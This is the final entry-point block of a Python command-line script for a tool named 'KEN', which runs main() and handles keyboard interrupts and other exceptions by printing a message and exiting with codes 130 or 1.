if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nKEN interrupted by user.")
        sys.exit(130)
    except Exception as exc:
        print(f"error: {exc}")
        sys.exit(1)
